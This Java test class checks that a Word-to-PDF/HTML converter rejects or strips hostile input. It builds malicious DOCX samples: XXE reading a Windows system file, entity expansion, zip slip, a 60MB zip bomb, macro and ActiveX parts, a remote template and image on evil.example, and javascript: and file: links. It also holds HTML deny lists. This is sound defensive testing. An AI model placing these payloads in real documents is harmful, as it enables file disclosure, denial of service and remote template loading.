package com.samsung.docgen;

import java.awt.Color;
import java.awt.Graphics2D;
import java.awt.image.BufferedImage;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

import javax.imageio.ImageIO;

import org.apache.pdfbox.pdmodel.PDDocument;
import org.apache.pdfbox.text.PDFTextStripper;
import com.samsung.docgen.core.ConversionLimitException;
import com.samsung.docgen.core.ConversionOptions;
import com.samsung.docgen.core.ConversionReport;
import com.samsung.docgen.convert.docx.DocxConverter;
import com.samsung.docgen.core.XlsxSecurityException;
import com.samsung.docgen.convert.xlsx.XlsxToPdfConverter;

/**
 * Word 문서 변환 확인 (SampleRunner에서 호출).
 *
 * <ul>
 * <li>자동 생성 docx와 samples 폴더의 docx: PDF·HTML 변환 성공, 쪽 수·글자 확인</li>
 * <li>보안 샘플: 매크로·ActiveX·XXE·zip slip·zip bomb·패키지 밖 관계는 거부,
 * 포함된 개체·외부 그림·외부 서식 파일·위험한 링크는 제거</li>
 * <li>제한: 쪽 수 제한 초과는 ConversionLimitException</li>
 * </ul>
 */
final class DocxCheck {

    private static final String DOC = "word/document.xml";
    private static final String DOC_RELS = "word/_rels/document.xml.rels";
    private static final String REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";

    private final List<String> failures = new ArrayList<String>();
    private int passed;
    private final DocxConverter docx;
    private final File dir;

    private DocxCheck(XlsxToPdfConverter converter, File outDir) {
        this.docx = new DocxConverter(converter);
        this.dir = new File(outDir, "docx");
        dir.mkdirs();
    }

    int passed() {
        return passed;
    }

    List<String> failures() {
        return failures;
    }

    /** 샘플 docx를 PDF·HTML로 변환해 확인하고 결과를 돌려줌 (실패 수는 SampleRunner가 합산) */
    static DocxCheck run(File[] samples, XlsxToPdfConverter converter, File outDir) throws Exception {
        DocxCheck c = new DocxCheck(converter, outDir);
        File gen = new File(c.dir, "generated");
        gen.mkdirs();
        File basic = new File(gen, "basic.docx");
        writeBasic(basic);
        c.convert(basic, 3, new String[] {"문서 제목", "Hello 링크", "표 내용", "셋째 쪽", "각주 내용"});
        for (File f : samples) {
            c.convert(f, -1, new String[0]);
        }
        for (File f : securitySamples(basic, gen)) {
            c.blocked(f);
        }
        for (File f : neutralizedSamples(basic, gen)) {
            c.neutralized(f);
        }
        c.pageLimit(basic);
        System.out.println("DOCX 확인: 통과 " + c.passed + "건, 실패 " + c.failures.size() + "건");
        return c;
    }

    // ---------------------------------------------------------------- 판정

    /** PDF·HTML 모두 변환되고, 쪽 수와 글자가 맞는지 */
    private void convert(File f, int pages, String[] texts) {
        String name = f.getName();
        File pdf = new File(dir, base(f) + ".pdf");
        File html = new File(dir, base(f) + ".html");
        try {
            long t = System.currentTimeMillis();
            ConversionReport r = docx.toPdf(f, pdf);
            long pdfMs = System.currentTimeMillis() - t;
            t = System.currentTimeMillis();
            ConversionReport h = docx.toHtml(f, html);
            long htmlMs = System.currentTimeMillis() - t;
            List<String> problems = new ArrayList<String>();
            if (pages >= 0 && r.getPageCount() != pages) {
                problems.add("PDF 쪽 수 " + r.getPageCount() + " (예상 " + pages + ")");
            }
            if (h.getPageCount() != r.getPageCount()) {
                problems.add("HTML 쪽 수 " + h.getPageCount() + " ≠ PDF " + r.getPageCount());
            }
            String pdfText;
            try (PDDocument d = PDDocument.load(pdf)) {
                if (d.getNumberOfPages() != r.getPageCount()) {
                    problems.add("PDF 실제 쪽 수 " + d.getNumberOfPages());
                }
                pdfText = new PDFTextStripper().getText(d);
            }
            String doc = new String(Files.readAllBytes(html.toPath()), StandardCharsets.UTF_8);
            int svgs = count(doc, "<svg class=\"slide\"");
            if (svgs != h.getPageCount()) {
                problems.add("HTML의 svg " + svgs + "개");
            }
            String htmlText = doc.replaceAll("<style>[^<]*</style>", "").replaceAll("<[^>]*>", "");
            for (String s : texts) {
                if (!pdfText.contains(s)) {
                    problems.add("PDF에 글자 없음: " + s);
                }
                if (!htmlText.contains(s)) {
                    problems.add("HTML에 글자 없음: " + s);
                }
            }
            if (doc.matches("(?s).*[\uF000-\uF0FF].*")) {
                problems.add("HTML에 기호 글꼴 전용 코드(F0xx)가 남음");
            }
            problems.addAll(unsafeHtml(doc));
            if (problems.isEmpty()) {
                System.out.println("[통과] " + name + " -> PDF " + r.getPageCount() + "쪽 " + pdfMs + "ms ("
                        + pdf.length() / 1024 + "KB), HTML " + htmlMs + "ms (" + html.length() / 1024 + "KB)");
                for (String s : r.getRemovedItems()) {
                    System.out.println("       제거: " + s);
                }
                for (String s : r.getWarnings()) {
                    System.out.println("       경고: " + s);
                }
                passed++;
            } else {
                fail(name, problems.toString());
            }
        } catch (Exception e) {
            fail(name, "변환 실패: " + e);
        }
    }

    /** 거부되어야 하는 파일 (PDF·HTML 모두) */
    private void blocked(File f) {
        for (int k = 0; k < 2; k++) {
            String what = f.getName() + (k == 0 ? " PDF" : " HTML");
            File out = new File(dir, base(f) + (k == 0 ? ".pdf" : ".html"));
            try {
                if (k == 0) {
                    docx.toPdf(f, out);
                } else {
                    docx.toHtml(f, out);
                }
                fail(what, "거부되지 않음");
            } catch (XlsxSecurityException e) {
                if (out.exists()) {
                    fail(what, "거부되었지만 출력 파일이 남음");
                } else if (leaks(e.getMessage())) {
                    fail(what, "예외 메시지에 내부 정보: " + e.getMessage());
                } else {
                    System.out.println("[통과] " + what + " 거부: " + e.getMessage());
                    passed++;
                }
            } catch (Exception e) {
                fail(what, "보안 예외가 아닌 오류: " + e);
            }
        }
    }

    /** 위험한 부분만 제거하고 변환되어야 하는 파일 */
    private void neutralized(File f) {
        for (int k = 0; k < 2; k++) {
            String what = f.getName() + (k == 0 ? " PDF" : " HTML");
            File out = new File(dir, base(f) + (k == 0 ? ".pdf" : ".html"));
            try {
                ConversionReport r = k == 0 ? docx.toPdf(f, out) : docx.toHtml(f, out);
                String body = new String(Files.readAllBytes(out.toPath()), StandardCharsets.ISO_8859_1);
                List<String> problems = new ArrayList<String>();
                if (r.getRemovedItems().isEmpty()) {
                    problems.add("제거 항목 없음");
                }
                String lower = body.toLowerCase(java.util.Locale.ROOT);
                for (String bad : new String[] {"javascript:", "file:", "evil.example"}) {
                    if (lower.contains(bad)) {
                        problems.add("출력에 남은 주소: " + bad);
                    }
                }
                if (problems.isEmpty()) {
                    System.out.println("[통과] " + what + " 무력화 후 변환: " + r.getRemovedItems());
                    passed++;
                } else {
                    fail(what, problems.toString());
                }
            } catch (Exception e) {
                fail(what, "변환 실패: " + e);
            }
        }
    }

    /** 쪽 수 제한 */
    private void pageLimit(File basic) {
        ConversionOptions o = new ConversionOptions();
        o.setMaxPages(2);
        File out = new File(dir, "limit.pdf");
        try {
            new DocxConverter(o).toPdf(basic, out);
            fail("쪽 수 제한", "제한을 넘었는데 변환됨");
        } catch (ConversionLimitException e) {
            if (out.exists()) {
                fail("쪽 수 제한", "제한 초과인데 출력 파일이 남음");
            } else {
                System.out.println("[통과] 쪽 수 제한: " + e.getMessage());
                passed++;
            }
        } catch (Exception e) {
            fail("쪽 수 제한", "다른 오류: " + e);
        }
    }

    /** 예외 메시지에 경로·클래스 이름 같은 내부 정보가 있는지 */
    private static boolean leaks(String msg) {
        if (msg == null) {
            return false;
        }
        String m = msg.toLowerCase(java.util.Locale.ROOT);
        return m.contains(":\\") || m.contains("exception") || m.contains(".java") || m.contains("com.samsung")
                || m.contains("/tmp") || m.contains("\\users\\");
    }

    /** HTML에 스크립트·외부 주소가 없어야 함 (링크는 http/https/mailto만) */
    private static List<String> unsafeHtml(String doc) {
        List<String> out = new ArrayList<String>();
        String lower = doc.toLowerCase(java.util.Locale.ROOT);
        for (String bad : new String[] {"<script", "javascript:", "<iframe", "<object", "<embed", "<foreignobject",
            " onload=", " onclick=", "@import"}) {
            if (lower.contains(bad)) {
                out.add("HTML에 위험한 내용: " + bad);
            }
        }
        int i = 0;
        while ((i = lower.indexOf("href=\"", i)) >= 0) {
            i += 6;
            String v = lower.substring(i, Math.min(lower.length(), i + 12));
            if (!(v.startsWith("#") || v.startsWith("data:image/") || v.startsWith("http://")
                    || v.startsWith("https://") || v.startsWith("mailto:"))) {
                out.add("HTML에 허용하지 않는 주소: " + v);
            }
        }
        return out;
    }

    private void fail(String what, String why) {
        System.out.println("[실패] " + what + " " + why);
        failures.add(what + " (" + why + ")");
    }

    private static int count(String s, String sub) {
        int n = 0;
        int i = 0;
        while ((i = s.indexOf(sub, i)) >= 0) {
            n++;
            i += sub.length();
        }
        return n;
    }

    private static String base(File f) {
        String n = f.getName();
        int dot = n.lastIndexOf('.');
        return dot > 0 ? n.substring(0, dot) : n;
    }

    // ---------------------------------------------------------------- 샘플 생성

    /**
     * 3쪽 문서: 제목·링크·각주·그림(1쪽), 표(2쪽), 글자(3쪽).
     * 부분 XML을 직접 써서 보안 샘플이 정확히 한 곳만 바꾸도록 함.
     */
    private static void writeBasic(File target) throws IOException {
        String w = "xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\""
                + " xmlns:r=\"" + REL + "\""
                + " xmlns:wp=\"http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing\""
                + " xmlns:a=\"http://schemas.openxmlformats.org/drawingml/2006/main\""
                + " xmlns:pic=\"http://schemas.openxmlformats.org/drawingml/2006/picture\"";
        String pageBreak = "<w:p><w:r><w:br w:type=\"page\"/></w:r></w:p>";
        String cell = "<w:tc><w:tcPr><w:tcW w:w=\"3000\" w:type=\"dxa\"/></w:tcPr><w:p><w:r><w:t>%s</w:t></w:r></w:p></w:tc>";
        String border = "<w:tblBorders><w:top w:val=\"single\" w:sz=\"4\"/><w:left w:val=\"single\" w:sz=\"4\"/>"
                + "<w:bottom w:val=\"single\" w:sz=\"4\"/><w:right w:val=\"single\" w:sz=\"4\"/>"
                + "<w:insideH w:val=\"single\" w:sz=\"4\"/><w:insideV w:val=\"single\" w:sz=\"4\"/></w:tblBorders>";
        String document = "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>"
                + "<w:document " + w + "><w:body>"
                + "<w:p><w:pPr><w:jc w:val=\"center\"/></w:pPr><w:r><w:rPr><w:b/><w:sz w:val=\"40\"/></w:rPr>"
                + "<w:t>문서 제목</w:t></w:r></w:p>"
                + "<w:p><w:hyperlink r:id=\"rIdLink\"><w:r><w:rPr><w:color w:val=\"0563C1\"/><w:u w:val=\"single\"/></w:rPr>"
                + "<w:t>Hello 링크</w:t></w:r></w:hyperlink>"
                + "<w:r><w:t xml:space=\"preserve\"> 각주가 있는 문장</w:t></w:r>"
                + "<w:r><w:rPr><w:vertAlign w:val=\"superscript\"/></w:rPr><w:footnoteReference w:id=\"1\"/></w:r></w:p>"
                + "<w:p><w:r><w:drawing><wp:inline><wp:extent cx=\"1524000\" cy=\"1016000\"/><wp:docPr id=\"1\" name=\"그림 1\"/>"
                + "<a:graphic><a:graphicData uri=\"http://schemas.openxmlformats.org/drawingml/2006/picture\">"
                + "<pic:pic><pic:nvPicPr><pic:cNvPr id=\"1\" name=\"image1.png\"/><pic:cNvPicPr/></pic:nvPicPr>"
                + "<pic:blipFill><a:blip r:embed=\"rIdImg\"/><a:stretch><a:fillRect/></a:stretch></pic:blipFill>"
                + "<pic:spPr><a:xfrm><a:off x=\"0\" y=\"0\"/><a:ext cx=\"1524000\" cy=\"1016000\"/></a:xfrm>"
                + "<a:prstGeom prst=\"rect\"><a:avLst/></a:prstGeom></pic:spPr></pic:pic></a:graphicData></a:graphic>"
                + "</wp:inline></w:drawing></w:r></w:p>"
                + pageBreak
                + "<w:tbl><w:tblPr><w:tblW w:w=\"6000\" w:type=\"dxa\"/>" + border + "</w:tblPr>"
                + "<w:tblGrid><w:gridCol w:w=\"3000\"/><w:gridCol w:w=\"3000\"/></w:tblGrid>"
                + "<w:tr>" + String.format(cell, "머리 1") + String.format(cell, "머리 2") + "</w:tr>"
                + "<w:tr>" + String.format(cell, "표 내용 1") + String.format(cell, "표 내용 2") + "</w:tr>"
                + "</w:tbl><w:p/>"
                + pageBreak
                + "<w:p><w:r><w:t>셋째 쪽 글자</w:t></w:r></w:p>"
                + "<w:sectPr><w:pgSz w:w=\"11906\" w:h=\"16838\"/>"
                + "<w:pgMar w:top=\"1440\" w:right=\"1440\" w:bottom=\"1440\" w:left=\"1440\" w:header=\"720\" w:footer=\"720\" w:gutter=\"0\"/>"
                + "</w:sectPr></w:body></w:document>";
        String footnotes = "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>"
                + "<w:footnotes " + w + ">"
                + "<w:footnote w:type=\"separator\" w:id=\"-1\"><w:p><w:r><w:separator/></w:r></w:p></w:footnote>"
                + "<w:footnote w:type=\"continuationSeparator\" w:id=\"0\"><w:p><w:r><w:continuationSeparator/></w:r></w:p></w:footnote>"
                + "<w:footnote w:id=\"1\"><w:p><w:r><w:rPr><w:vertAlign w:val=\"superscript\"/></w:rPr><w:footnoteRef/></w:r>"
                + "<w:r><w:t xml:space=\"preserve\"> 각주 내용</w:t></w:r></w:p></w:footnote></w:footnotes>";
        String settings = "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>"
                + "<w:settings " + w + "><w:defaultTabStop w:val=\"800\"/></w:settings>";
        String styles = "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>"
                + "<w:styles " + w + "><w:docDefaults><w:rPrDefault><w:rPr>"
                + "<w:rFonts w:ascii=\"맑은 고딕\" w:eastAsia=\"맑은 고딕\" w:hAnsi=\"맑은 고딕\"/>"
                + "<w:sz w:val=\"20\"/><w:lang w:val=\"en-US\" w:eastAsia=\"ko-KR\"/></w:rPr></w:rPrDefault>"
                + "<w:pPrDefault><w:pPr><w:spacing w:after=\"160\" w:line=\"259\" w:lineRule=\"auto\"/></w:pPr></w:pPrDefault>"
                + "</w:docDefaults></w:styles>";
        String types = "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>"
                + "<Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\">"
                + "<Default Extension=\"rels\" ContentType=\"application/vnd.openxmlformats-package.relationships+xml\"/>"
                + "<Default Extension=\"xml\" ContentType=\"application/xml\"/>"
                + "<Default Extension=\"png\" ContentType=\"image/png\"/>"
                + "<Override PartName=\"/word/document.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml\"/>"
                + "<Override PartName=\"/word/styles.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.wordprocessingml.styles+xml\"/>"
                + "<Override PartName=\"/word/settings.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml\"/>"
                + "<Override PartName=\"/word/footnotes.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.wordprocessingml.footnotes+xml\"/>"
                + "</Types>";
        String rootRels = "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>"
                + "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">"
                + "<Relationship Id=\"rId1\" Type=\"" + REL + "/officeDocument\" Target=\"word/document.xml\"/>"
                + "</Relationships>";
        String docRels = "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>"
                + "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">"
                + "<Relationship Id=\"rIdStyles\" Type=\"" + REL + "/styles\" Target=\"styles.xml\"/>"
                + "<Relationship Id=\"rIdSettings\" Type=\"" + REL + "/settings\" Target=\"settings.xml\"/>"
                + "<Relationship Id=\"rIdNotes\" Type=\"" + REL + "/footnotes\" Target=\"footnotes.xml\"/>"
                + "<Relationship Id=\"rIdImg\" Type=\"" + REL + "/image\" Target=\"media/image1.png\"/>"
                + "<Relationship Id=\"rIdLink\" Type=\"" + REL + "/hyperlink\" Target=\"https://example.com/\" TargetMode=\"External\"/>"
                + "</Relationships>";
        BufferedImage img = new BufferedImage(120, 80, BufferedImage.TYPE_INT_RGB);
        Graphics2D g = img.createGraphics();
        g.setColor(new Color(0x44, 0x72, 0xC4));
        g.fillRect(0, 0, 120, 80);
        g.setColor(Color.WHITE);
        g.fillOval(30, 10, 60, 60);
        g.dispose();
        ByteArrayOutputStream png = new ByteArrayOutputStream();
        ImageIO.write(img, "png", png);

        Map<String, byte[]> parts = new LinkedHashMap<String, byte[]>();
        parts.put("[Content_Types].xml", utf8(types));
        parts.put("_rels/.rels", utf8(rootRels));
        parts.put(DOC, utf8(document));
        parts.put(DOC_RELS, utf8(docRels));
        parts.put("word/styles.xml", utf8(styles));
        parts.put("word/settings.xml", utf8(settings));
        parts.put("word/footnotes.xml", utf8(footnotes));
        parts.put("word/media/image1.png", png.toByteArray());
        try (ZipOutputStream zos = new ZipOutputStream(new FileOutputStream(target))) {
            for (Map.Entry<String, byte[]> e : parts.entrySet()) {
                zos.putNextEntry(new ZipEntry(e.getKey()));
                zos.write(e.getValue());
                zos.closeEntry();
            }
        }
    }

    private static byte[] utf8(String s) {
        return s.getBytes(StandardCharsets.UTF_8);
    }

    /** 거부되어야 하는 파일 */
    private static List<File> securitySamples(File basic, File dir) throws IOException {
        List<File> out = new ArrayList<File>();

        File notZip = new File(dir, "sec-not-zip.docx");
        Files.write(notZip.toPath(), "이것은 ZIP이 아닙니다".getBytes(StandardCharsets.UTF_8));
        out.add(notZip);

        // 엑셀 파일을 docx로 (주 내용 형식이 다름)
        File basicXlsx = new File(dir, "../../generated/basic.xlsx");
        if (basicXlsx.isFile()) {
            File wrong = new File(dir, "sec-xlsx-as-docx.docx");
            Files.copy(basicXlsx.toPath(), wrong.toPath(), java.nio.file.StandardCopyOption.REPLACE_EXISTING);
            out.add(wrong);
        }

        // 매크로 사용 문서 (docm 내용 형식)
        out.add(SampleRunner.rewrite(basic, new File(dir, "sec-docm.docx"),
                new SampleRunner.Replacer("[Content_Types].xml", "wordprocessingml.document.main+xml",
                        "ms-word.document.macroEnabled.main+xml"), null));

        // vbaProject
        Map<String, byte[]> vba = new LinkedHashMap<String, byte[]>();
        vba.put("word/vbaProject.bin", new byte[] {0, 1, 2, 3});
        out.add(SampleRunner.rewrite(basic, new File(dir, "sec-docx-macro.docx"),
                new SampleRunner.Replacer("[Content_Types].xml", "</Types>",
                        "<Override PartName=\"/word/vbaProject.bin\""
                                + " ContentType=\"application/vnd.ms-office.vbaProject\"/></Types>"), vba));

        // ActiveX 컨트롤
        Map<String, byte[]> ax = new LinkedHashMap<String, byte[]>();
        ax.put("word/activeX/activeX1.xml", ("<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
                + "<ax:ocx xmlns:ax=\"http://schemas.microsoft.com/office/2006/activeX\" ax:classid=\"{00000000-0000-0000-0000-000000000000}\"/>")
                .getBytes(StandardCharsets.UTF_8));
        out.add(SampleRunner.rewrite(basic, new File(dir, "sec-docx-activex.docx"), null, ax));

        // XXE: 본문·각주 XML에 DOCTYPE/외부 개체
        Map<String, String> xxe = new LinkedHashMap<String, String>();
        xxe.put(DOC, "<!DOCTYPE w:document [<!ENTITY xxe SYSTEM \"file:///C:/Windows/win.ini\">]>");
        out.add(SampleRunner.rewrite(basic, new File(dir, "sec-docx-xxe.docx"), new SampleRunner.XmlPrefixer(xxe),
                null));
        Map<String, String> xxe2 = new LinkedHashMap<String, String>();
        xxe2.put("word/footnotes.xml", "<!DOCTYPE w:footnotes [<!ENTITY a \"aaaaaaaaaa\"><!ENTITY b \"&a;&a;&a;&a;\">]>");
        out.add(SampleRunner.rewrite(basic, new File(dir, "sec-docx-xxe-notes.docx"),
                new SampleRunner.XmlPrefixer(xxe2), null));

        // 경로 조작 항목명
        Map<String, byte[]> slip = new LinkedHashMap<String, byte[]>();
        slip.put("../../evil.xml", "<x/>".getBytes(StandardCharsets.UTF_8));
        out.add(SampleRunner.rewrite(basic, new File(dir, "sec-docx-zip-slip.docx"), null, slip));

        // 패키지 밖을 가리키는 내부 관계
        out.add(SampleRunner.rewrite(basic, new File(dir, "sec-docx-outside.docx"),
                new SampleRunner.Replacer(DOC_RELS, "</Relationships>",
                        "<Relationship Id=\"rIdX\" Type=\"" + REL + "/image\""
                                + " Target=\"../../../../secret.png\"/></Relationships>"), null));

        // zip bomb: 압축 해제하면 60MB가 되는 항목
        out.add(bomb(basic, new File(dir, "sec-docx-bomb.docx")));
        return out;
    }

    /** 위험한 부분만 제거하고 변환되어야 하는 파일 */
    private static List<File> neutralizedSamples(File basic, File dir) throws IOException {
        List<File> out = new ArrayList<File>();

        // 포함된 OLE 개체
        Map<String, byte[]> ole = new LinkedHashMap<String, byte[]>();
        ole.put("word/embeddings/oleObject1.bin", new byte[] {(byte) 0xD0, (byte) 0xCF, 0x11, (byte) 0xE0});
        out.add(SampleRunner.rewrite(basic, new File(dir, "sec-docx-ole.docx"),
                new SampleRunner.Replacer(DOC_RELS, "</Relationships>",
                        "<Relationship Id=\"rIdOle\" Type=\"" + REL + "/oleObject\""
                                + " Target=\"embeddings/oleObject1.bin\"/></Relationships>"), ole));

        // 외부 주소 그림 (연결된 그림): 그림 관계를 외부 주소로
        out.add(SampleRunner.rewrite(basic, new File(dir, "sec-docx-ext-image.docx"),
                new SampleRunner.Replacer(DOC_RELS, "Target=\"media/image1.png\"/>",
                        "Target=\"http://evil.example/a.png\" TargetMode=\"External\"/>"), null));

        // 외부 서식 파일 (attachedTemplate: 열 때 원격 서식 파일을 읽게 하는 공격)
        Map<String, byte[]> tpl = new LinkedHashMap<String, byte[]>();
        tpl.put("word/_rels/settings.xml.rels", utf8("<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>"
                + "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">"
                + "<Relationship Id=\"rIdTpl\" Type=\"" + REL + "/attachedTemplate\""
                + " Target=\"http://evil.example/t.dotm\" TargetMode=\"External\"/></Relationships>"));
        out.add(SampleRunner.rewrite(basic, new File(dir, "sec-docx-template.docx"),
                new SampleRunner.Replacer("word/settings.xml", "<w:defaultTabStop",
                        "<w:attachedTemplate r:id=\"rIdTpl\"/><w:defaultTabStop"), tpl));

        // 스크립트·로컬 파일 링크
        out.add(SampleRunner.rewrite(basic, new File(dir, "sec-docx-js-link.docx"),
                new SampleRunner.Replacer(DOC_RELS, "https://example.com/", "javascript:alert(1)"), null));
        out.add(SampleRunner.rewrite(basic, new File(dir, "sec-docx-file-link.docx"),
                new SampleRunner.Replacer(DOC_RELS, "https://example.com/", "file:///C:/Windows/win.ini"), null));
        return out;
    }

    /** 원본 항목 + 0으로 채운 큰 항목 */
    private static File bomb(File basic, File target) throws IOException {
        File tmp = SampleRunner.rewrite(basic, new File(target.getPath() + ".tmp"), null, null);
        try (java.util.zip.ZipFile zip = new java.util.zip.ZipFile(tmp);
             ZipOutputStream zos = new ZipOutputStream(new FileOutputStream(target))) {
            java.util.Enumeration<? extends ZipEntry> en = zip.entries();
            byte[] buf = new byte[8192];
            while (en.hasMoreElements()) {
                ZipEntry e = en.nextElement();
                zos.putNextEntry(new ZipEntry(e.getName()));
                try (java.io.InputStream in = zip.getInputStream(e)) {
                    int n;
                    while ((n = in.read(buf)) > 0) {
                        zos.write(buf, 0, n);
                    }
                }
                zos.closeEntry();
            }
            zos.putNextEntry(new ZipEntry("word/bomb.xml"));
            byte[] zeros = new byte[1 << 20];
            for (int i = 0; i < 60; i++) {
                zos.write(zeros);
            }
            zos.closeEntry();
        } finally {
            Files.deleteIfExists(tmp.toPath());
        }
        return target;
    }
}
